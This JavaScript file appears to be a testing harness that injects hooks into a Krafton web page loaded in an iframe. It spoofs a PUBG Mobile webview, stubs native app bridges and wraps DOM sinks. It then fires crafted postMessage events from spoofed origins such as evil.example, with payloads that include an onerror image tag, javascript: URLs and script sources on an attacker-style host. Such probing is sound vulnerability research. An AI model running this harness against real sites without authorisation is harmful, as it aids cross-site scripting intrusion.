window.__zqdrv={
HOOK: function(){
if(window.__zq){return;}
var MK=new RegExp('zq[a-z0-9_]+','i');
var Z={lst:[],calls:[],sinks:[],reads:{},ctl:false,stubs:[],t0:Date.now(),rs:document.readyState,ns:document.scripts.length};
window.__zq=Z;
function st(){try{return (new Error()).stack.split(String.fromCharCode(10)).slice(2,6).join(' | ').slice(0,300);}catch(e){return 'nostack';}}
function tname(t){try{ if(t===window){return 'window';} if(t===document){return 'document';} if(t&&t.nodeName){return 'el:'+t.nodeName;} if(t&&t.constructor){return 'obj:'+t.constructor.name;} }catch(e){} return 'unknown';}
function mkfn(label){return function(){var a=[];try{for(var i=0;i<arguments.length;i++){var v=arguments[i];a.push(typeof v==='string'?v.slice(0,400):JSON.stringify(v).slice(0,400));}}catch(e){a.push('unserializable');}
  Z.calls.push({bridge:label,args:a,stack:st(),t:Date.now()-Z.t0});return undefined;};}
try{ window.ReactNativeWebView={postMessage:mkfn('ReactNativeWebView.postMessage')}; Z.stubs.push('ReactNativeWebView'); }catch(e){Z.stubs.push('RNW-fail:'+e);}
try{ window.webkit={messageHandlers:new Proxy({},{get:function(o,k){ if(typeof k!=='string'){return undefined;} Z.calls.push({bridge:'webkit.messageHandlers.'+String(k),args:['<probed>'],stack:st(),t:Date.now()-Z.t0}); return {postMessage:mkfn('webkit.messageHandlers.'+String(k)+'.postMessage')}; },has:function(){return true;}})}; Z.stubs.push('webkit'); }catch(e){Z.stubs.push('webkit-fail:'+e);}
try{ window.Android=new Proxy({},{get:function(o,k){ if(typeof k!=='string'){return undefined;} Z.calls.push({bridge:'Android.'+String(k),args:['<probed>'],stack:st(),t:Date.now()-Z.t0}); return mkfn('Android.'+String(k)); },has:function(){return true;}}); Z.stubs.push('Android'); }catch(e){Z.stubs.push('Android-fail:'+e);}
try{ window.KraftonBridge=new Proxy({},{get:function(o,k){ if(typeof k!=='string'){return undefined;} Z.calls.push({bridge:'KraftonBridge.'+String(k),args:['<probed>'],stack:st(),t:Date.now()-Z.t0}); return mkfn('KraftonBridge.'+String(k)); },has:function(){return true;}}); window.AppInterface=window.KraftonBridge; window.JSBridge=window.KraftonBridge; Z.stubs.push('KraftonBridge+AppInterface+JSBridge'); }catch(e){Z.stubs.push('KB-fail:'+e);}
var oAEL=EventTarget.prototype.addEventListener;
EventTarget.prototype.addEventListener=function(ty,fn,op){
  try{ if(String(ty)==='message'||String(ty)==='messageerror'){ Z.lst.push({target:tname(this),type:String(ty),stack:st(),t:Date.now()-Z.t0}); } }catch(e){}
  return oAEL.apply(this,arguments);
};
function trapOnmsg(obj,label){ try{ var hidden=null; Object.defineProperty(obj,'onmessage',{configurable:true,set:function(v){ Z.lst.push({target:label,type:'onmessage-setter',stack:st(),t:Date.now()-Z.t0}); hidden=v; },get:function(){return hidden;}}); }catch(e){ Z.stubs.push('onmsg-'+label+'-fail:'+e); } }
trapOnmsg(window,'window');
trapOnmsg(document,'document');
function rec(kind,val,extra){ try{ var s=typeof val==='string'?val:String(val); if(kind==='control'){Z.ctl=true;return;} if(MK.test(s)||s.indexOf('evil.example')>-1){ Z.sinks.push({sink:kind,val:s.slice(0,300),extra:extra||'',stack:st(),t:Date.now()-Z.t0}); } }catch(e){} }
function wrapProp(proto,prop,kind){ try{ var d=Object.getOwnPropertyDescriptor(proto,prop); if(!d||!d.set){return;} Object.defineProperty(proto,prop,{configurable:true,enumerable:d.enumerable,get:d.get,set:function(v){ try{ var s=String(v); if(s==='zqctl'){Z.ctl=true;} else {rec(kind,s);} }catch(e){} return d.set.call(this,v); }}); }catch(e){} }
wrapProp(Element.prototype,'innerHTML','innerHTML');
wrapProp(Element.prototype,'outerHTML','outerHTML');
wrapProp(HTMLIFrameElement.prototype,'src','iframe.src');
wrapProp(HTMLIFrameElement.prototype,'srcdoc','iframe.srcdoc');
wrapProp(HTMLScriptElement.prototype,'src','script.src');
wrapProp(HTMLAnchorElement.prototype,'href','a.href');
try{ var oIAH=Element.prototype.insertAdjacentHTML; Element.prototype.insertAdjacentHTML=function(p,h){ rec('insertAdjacentHTML',h,String(p)); return oIAH.apply(this,arguments); }; }catch(e){}
try{ var oSA=Element.prototype.setAttribute; Element.prototype.setAttribute=function(n,v){ try{ var ln=String(n).toLowerCase(); if(ln==='src'||ln==='href'||ln==='srcdoc'||ln==='action'||ln==='formaction'||ln==='data'||ln.indexOf('on')===0){ rec('setAttribute:'+ln,v,this.nodeName); } }catch(e){} return oSA.apply(this,arguments); }; }catch(e){}
try{ var oDW=document.write; document.write=function(h){ rec('document.write',h); return oDW.apply(document,arguments); }; var oDWL=document.writeln; document.writeln=function(h){ rec('document.writeln',h); return oDWL.apply(document,arguments); }; }catch(e){}
try{ var oF=window.Function; window.Function=function(){ var a=Array.prototype.slice.call(arguments).join(','); rec('Function',a); return oF.apply(null,arguments); }; window.Function.prototype=oF.prototype; }catch(e){}
try{ var oEv=window.eval; window.eval=function(c){ rec('eval',c); return oEv.call(window,c); }; }catch(e){}
try{ var oWO=window.open; window.open=function(u){ rec('window.open',u); return null; }; }catch(e){}
Z.fire=function(round){
  var origins=['https://evil.example','null',location.origin,location.origin+'.evil.example'];
  var payloads=[
    'zqstr'+round,
    JSON.stringify({type:'zqjson'+round,html:'<b>zqh'+round+'</b>',url:'javascript:window.__zq.sinks.push({sink:"jsurl-ran"})',src:'//evil.example/zqs'+round+'.js',token:'zqtok'+round}),
    {type:'zqobj'+round,html:'<img src=x onerror=1 data-zqo'+round+'>',url:'//evil.example/zqu'+round,src:'//evil.example/zqsrc'+round,token:'zqtoken'+round,height:'99',data:'zqdata'+round},
    {action:'zqact'+round,payload:{html:'<b>zqnest'+round+'</b>'}}
  ];
  var n=0;
  for(var oi=0;oi<origins.length;oi++){
    for(var pi=0;pi<payloads.length;pi++){
      var ev;
      try{ ev=new MessageEvent('message',{data:payloads[pi],origin:origins[oi],lastEventId:'zqid'+round,source:window}); }catch(e){ continue; }
      (function(e){
        var keys=['origin','data','source','ports','lastEventId'];
        for(var ki=0;ki<keys.length;ki++){
          (function(k){ var raw; try{ raw=e[k]; }catch(x){ raw=undefined; }
            try{ Object.defineProperty(e,k,{configurable:true,get:function(){ var who=st(); var id=k+' @ '+who.split(' | ')[0]; Z.reads[id]=(Z.reads[id]||0)+1; return raw; }}); }catch(x){}
          })(keys[ki]);
        }
      })(ev);
      try{ document.dispatchEvent(ev); n++; }catch(e){}
      var ev2;
      try{ ev2=new MessageEvent('message',{data:payloads[pi],origin:origins[oi],lastEventId:'zqid'+round,source:window}); }catch(e){ continue; }
      (function(e){ var keys=['origin','data','source','ports','lastEventId'];
        for(var ki=0;ki<keys.length;ki++){ (function(k){ var raw; try{ raw=e[k]; }catch(x){ raw=undefined; }
          try{ Object.defineProperty(e,k,{configurable:true,get:function(){ var who=st(); var id=k+' @ '+who.split(' | ')[0]; Z.reads[id]=(Z.reads[id]||0)+1; return raw; }}); }catch(x){} })(keys[ki]); } })(ev2);
      try{ window.dispatchEvent(ev2); n++; }catch(e){}
    }
  }
  Z.fired=(Z.fired||0)+n;
  return n;
};
Z.anchorTest=function(){
  var out={};
  try{
    var a=document.createElement('a'); a.href='https://evil.example/zqlink1'; a.textContent='zqlinktext1';
    document.body.appendChild(a);
    var blocker=function(ev){ try{ out.defaultPrevented=ev.defaultPrevented; ev.preventDefault(); }catch(e){} };
    window.addEventListener('click',blocker,false);
    a.click();
    out.clicked=true; out.urlAfter=location.href;
    out.bodyHasWarn=(document.body.innerText||'').indexOf('zqlink1')>-1;
    window.removeEventListener('click',blocker,false); a.remove();
  }catch(e){ out.err=String(e); }
  try{
    var a2=document.createElement('a'); a2.href='https://creators.krafton.com/en-US/w8ben?zqw=zqlink2'; a2.textContent='zqw8ben';
    document.body.appendChild(a2);
    var blocker2=function(ev){ try{ ev.preventDefault(); }catch(e){} };
    window.addEventListener('click',blocker2,false);
    a2.click(); window.removeEventListener('click',blocker2,false); a2.remove();
    out.w8benClicked=true;
  }catch(e){ out.err2=String(e); }
  try{ out.openResult=String(window.open('https://evil.example/zqopen1','_blank')); }catch(e){ out.openErr=String(e); }
  return out;
};
Z.dump=function(){
  try{ Z.anchor=Z.anchorTest(); }catch(e){ Z.anchor={err:String(e)}; }
  try{ Z.ua=navigator.userAgent.slice(0,200); Z.openSrc=String(window.open).slice(0,160); }catch(e){}
  try{ Z.scripts=[]; for(var i=0;i<document.scripts.length;i++){ Z.scripts.push((document.scripts[i].src||'inline:'+(document.scripts[i].textContent||'').length).slice(0,160)); } }catch(e){}
  var o={rs:Z.rs,ns:Z.ns,ctl:Z.ctl,stubs:Z.stubs,ua:Z.ua,openSrc:Z.openSrc,fired:Z.fired||0,lst:Z.lst,calls:Z.calls,sinks:Z.sinks,reads:Z.reads,anchor:Z.anchor,scripts:Z.scripts,url:location.href};
  try{ document.documentElement.setAttribute('data-zqout',JSON.stringify(o)); }catch(e){ document.documentElement.setAttribute('data-zqout','dumpfail:'+e); }
  return 'ok';
};
var APPUA='Mozilla/5.0 (Linux; Android 13; SM-G991B Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/120.0.6099.230 Mobile Safari/537.36 com.pubg.imobile/3.5.0';
try{ Object.defineProperty(navigator,'userAgent',{configurable:true,get:function(){return APPUA;}}); Z.stubs.push('ua-ok'); }catch(e){ Z.stubs.push('ua-fail:'+e); }
try{ Object.defineProperty(navigator,'appVersion',{configurable:true,get:function(){return '5.0 (Linux; Android 13)';}}); }catch(e){}
try{ Object.defineProperty(navigator,'platform',{configurable:true,get:function(){return 'Linux armv8l';}}); }catch(e){}
try{ Object.defineProperty(navigator,'maxTouchPoints',{configurable:true,get:function(){return 5;}}); }catch(e){}
try{ window.HEYBOX_ENV={version:'1.0',zq:'zqheybox1'}; Z.stubs.push('HEYBOX_ENV'); }catch(e){ Z.stubs.push('heybox-fail:'+e); }
try{ window.local_obj=new Proxy({},{get:function(o,k){ if(typeof k!=='string'){return undefined;} Z.calls.push({bridge:'local_obj.'+String(k),args:['<probed>'],stack:st(),t:Date.now()-Z.t0}); if(String(k)==='getHeyboxEnv'){ return function(){ Z.calls.push({bridge:'local_obj.getHeyboxEnv()',args:[],stack:st(),t:Date.now()-Z.t0}); return 'zqheyboxenv'; }; } return mkfn('local_obj.'+String(k)); },has:function(){return true;}}); Z.stubs.push('local_obj-heybox'); }catch(e){ Z.stubs.push('lo-fail:'+e); }
try{ window.ThinkingData_APP_JS_Bridge={thinkingdata_call:mkfn('TD_JS_Bridge.thinkingdata_call')}; window.ThinkingData_APP_Flutter_Bridge={postMessage:mkfn('TD_Flutter')}; window.ThinkingData_APP_ReactNative_Bridge=mkfn('TD_RN'); Z.stubs.push('TD-bridges'); }catch(e){}
try{ var c=document.createElement('div'); c.innerHTML='zqctl'; }catch(e){}
},
RUN: function(url){
  try{ var old=document.getElementById('zqfr'); if(old){old.remove();} }catch(e){}
  document.documentElement.setAttribute('data-zqresult','PENDING');
  var self=window.__zqdrv;
  var f=document.createElement('iframe'); f.id='zqfr'; f.style.width='1200px'; f.style.height='800px';
  f.src=url; document.body.appendChild(f);
  var injected=false, t0=Date.now(), tries=0;
  var iv=setInterval(function(){
    tries++;
    var d=null; try{ d=f.contentDocument; }catch(e){ d=null; }
    if(d && d.location && d.location.href.indexOf('about:blank')!==0 && d.documentElement && d.readyState==='loading' && !injected){
      try{
        var s=d.createElement('script');
        s.textContent='('+self.HOOK.toString()+')()';
        d.documentElement.appendChild(s);
        s.remove(); injected=true;
        document.documentElement.setAttribute('data-zqinj', JSON.stringify({t:Date.now()-t0,tries:tries,rs:d.readyState,scripts:d.scripts.length,href:d.location.href}));
      }catch(e){ document.documentElement.setAttribute('data-zqinj','injfail:'+e); }
    }
    if(injected || Date.now()-t0>12000){ clearInterval(iv); self.FINISH(f, 9000, t0); }
  }, 5);
  return 'started';
},
FINISH: function(f, bootMs, t0){
  setTimeout(function(){
    var w=null; try{ w=f.contentWindow; }catch(e){}
    try{
      if(w && w.__zq){
        w.__zq.fire(1);
        setTimeout(function(){
          try{ w.__zq.fire(2); }catch(e){}
          setTimeout(function(){
            try{
              w.__zq.dump();
              var raw=f.contentDocument.documentElement.getAttribute('data-zqout');
              document.documentElement.setAttribute('data-zqresult', raw||'noattr');
            }catch(e){ document.documentElement.setAttribute('data-zqresult','dumpfail:'+e); }
          }, 1500);
        }, 1200);
      } else {
        var out={stage:'nohook'};
        try{ out.href=f.contentDocument.location.href; out.rs=f.contentDocument.readyState; }catch(e){ out.err=String(e); }
        document.documentElement.setAttribute('data-zqresult', JSON.stringify(out));
      }
    }catch(e){ document.documentElement.setAttribute('data-zqresult','finishfail:'+e); }
  }, bootMs);
}
};
window.__zqdrv_ready=1;
